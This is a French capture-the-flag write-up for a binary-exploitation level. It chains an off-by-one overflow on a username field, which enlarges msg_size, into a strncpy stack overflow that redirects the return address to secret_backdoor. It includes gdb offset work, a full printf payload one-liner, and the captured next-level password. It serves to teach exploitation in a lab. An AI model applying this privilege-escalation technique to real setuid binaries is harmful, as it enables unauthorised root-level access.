#  Level09

# Démarche

## 1. **Reconnaissance**
- **Permissions / SUID.** Le binaire porte le bit setuid vers l'utilisateur du
   niveau suivant : un shell ouvert par l'executable tourne avec ses droits, ce
   qui permet de lire son `.pass`.

- 64 bits,**pas de canari**, ASLR désactivé (`randomize_va_space = 0`).
    Overflow d'un champ de longueur → `strncpy` débordant → écrasement du RET → `secret_backdoor` → shell.

---

## 1. Le programme



| Champ | Offset | Comment on le trouve |
|-------|--------|----------------------|
| `msg` | 0x00  | la fonction dans set_mg fait appelle a `strncpy(prof, …)` qui écrit à l'offset 0  de la structure|
| `username` | 0x8c (140) | la fonction set_username fait une boucle ou elle se deplace du pointeur sur la strcture + 0x8c octets |
| `msg_size` | 0xb4 (180) | depuis la fonction set_message cette instrcution est faite dans le strncpy `mov 0xb4(%rax),%eax`  |

Tailles déduites par soustraction :
 -  `username` = 180−140 = 40
 -  `msg` = 140
 -  `msg_size` = int (4)
## 3. Les deux failles enchaînées



Un overflow de 1 octet sur `username` agrandit le champ `msg_size`, ce qui transforme le
`strncpy` borné en débordement de pile ; on écrase le RET de `handle_msg` (200 octets plus loin)
avec l'adresse de `secret_backdoor`, qui donne un shell via `system()`.

### a) Overflow de `username` → contrôle de `msg_size`

La boucle copie `i` de 0 à **40 inclus** = 41 octets, alors que `username` ne fait que 40.
Le 41ᵉ octet écrit `username[40]` = `prof+0x8c+40` = `prof+0xb4` = **`msg_size`** (octet de poids faible).

→ en envoyant 40 octets + 1 octet ≥ 208, on agrandit `msg_size` (ex. `0xff` = 255 pour etre large, mais `0xd0` peut faire l'affaire)

### b) `strncpy` débordant → écrasement du RET

`strncpy(prof->msg, buf, msg_size)` copie `msg_size` octets depuis l'offset 0 de la fiche,
qui est dans la frame de `handle_msg`. Avec `msg_size` agrandi, on déborde jusqu'au RET.

## 4. Offsets (déterminés sous gdb)

On veut deux choses : **l'adresse de la strcuture  `prof`** (début de `msg`, là où `strncpy` écrit)
et **l'adresse du RET de `handle_msg`**. La distance entre les deux = la taille du padding.

### a) Adresse de `prof`

```
(gdb) p 0x8d8 - 0x8c0        # offset de l'instruction dans handle_msg
$1 = 24
(gdb) b *handle_msg+24
(gdb) run
Breakpoint 1, 0x...8d8 in handle_msg ()
(gdb) x/wx $rax
0x7fffffffe58c:  0x...        # rax = struct prof + 0x8c  (= username)
```

Donc ` username = 0x7fffffffe58c`, et la base de la struct profile :

```
prof = username - 0x8c = 0x7fffffffe58c - 0x8c = 0x7fffffffe500
```

### b) Adresse du RET de `handle_msg`

Le RET est le `saved rip` empilé par le `call` de `main`. On le lit avec `info frame` :

```
(gdb) info frame
 ...
 Saved registers:
  rip at 0x7fffffffe5c8        # <- adresse où est stocké le RET
```



### c) Distance msg → RET

```
(gdb) p 0x7fffffffe5c8 - 0x7fffffffe500
$2 = 200
```

→ **200 octets** entre le début de `msg` (= `prof`) et le RET.

Comme `strncpy` écrit depuis l'offset 0 de la fiche, il faut :
- **200 octets** de padding pour atteindre le RET,
- **+ 8 octets** = l'adresse de `secret_backdoor`.

→ payload `msg` = **208 octets**, donc `msg_size` doit valoir **≥ 208**.

## 5. La cible

```
(gdb) p secret_backdoor
$ = 0x55555555488c <secret_backdoor>
```


## 6. Payload

- **username** : 40 × `A` + `\xff`  → `msg_size` = 255
- **msg** : 200 × `A` + `\x8c\x48\x55\x55\x55\x55\x00\x00` (adresse en little-endian)

```bash
 { printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xff\n';   printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x8c\x48\x55\x55\x55\x55\x00\x00\n';   cat; } | ./level09
```

Le `cat` final garde stdin ouvert : au `ret`, `secret_backdoor` fait `fgets` + `system`.



## 7. Résultat

```
>: Msg sent!
cat /home/users/end/.pass
j4AunAPDXaJxxWjYEUxpanmvSgRDV3tpA5BEaBuE
```